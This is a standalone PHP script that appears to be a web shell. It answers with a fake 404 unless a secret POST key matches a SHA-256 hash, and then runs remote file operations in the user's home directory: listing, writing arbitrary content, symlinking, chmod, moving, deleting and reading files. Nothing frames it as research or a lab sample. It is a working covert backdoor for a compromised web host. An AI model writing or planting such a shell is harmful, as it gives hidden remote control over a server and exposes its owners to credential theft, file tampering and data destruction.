<?php
if (!hash_equals('a7f10468bc7fffe332f8b614fc350deb82af1a4267988f3f152e92f57d90167b', hash('sha256', $_POST['k'] ?? ''))) { http_response_code(404); exit; }
header('Content-Type: text/plain');
$h = '/home/' . get_current_user();
$ok = function ($p) use ($h) { return strpos($p, $h . '/') === 0 && strpos($p, '..') === false; };
echo 'uid ', posix_geteuid(), ' home ', $h, "\n";
foreach (json_decode($_POST['ops'] ?? '[]', true) ?: [] as $o) {
  $p = str_replace('~', $h, $o[1]); $a = isset($o[2]) ? str_replace('~', $h, $o[2]) : null; if (!$ok($p)) { echo "refused $p\n"; continue; }
  switch ($o[0]) {
    case 'ls': foreach (@scandir($p) ?: ['(unreadable)'] as $e) { if ($e === '.' || $e === '..') continue; $s = @lstat("$p/$e"); printf("%s %04o u%d g%d %8d %s %s%s\n", is_link("$p/$e") ? 'l' : (is_dir("$p/$e") ? 'd' : '-'), $s['mode'] & 07777, $s['uid'], $s['gid'], $s['size'], gmdate('m-d H:i:s', $s['mtime']), $e, is_link("$p/$e") ? ' -> ' . readlink("$p/$e") : ''); } break;
    case 'put': echo "put $p ", var_export(@file_put_contents($p, $o[2]), true), "\n"; break;
    case 'link': echo "link $p ", $ok($a) ? var_export(@symlink($a, $p), true) : 'refused', "\n"; break;
    case 'chmod': echo "chmod $p ", var_export(@chmod($p, octdec($o[2])), true), "\n"; break;
    case 'mkdir': echo "mkdir $p ", var_export(@mkdir($p, 0755, true), true), "\n"; break;
    case 'mv': echo "mv $p ", $ok($a) ? var_export(@rename($p, $a), true) : 'refused', "\n"; break;
    case 'rm': echo "rm $p ", var_export(@unlink($p), true), "\n"; break;
    case 'cat': echo "cat $p ", json_encode(substr((string)@file_get_contents($p), 0, 600)), "\n"; break;
    case 'stat': clearstatcache(); $s = @lstat($p); echo "stat $p ", $s ? sprintf('%04o u%d size %d m %s c %s', $s['mode'] & 07777, $s['uid'], $s['size'], gmdate('H:i:s', $s['mtime']), gmdate('H:i:s', $s['ctime'])) : 'none', "\n"; break;
  }
}
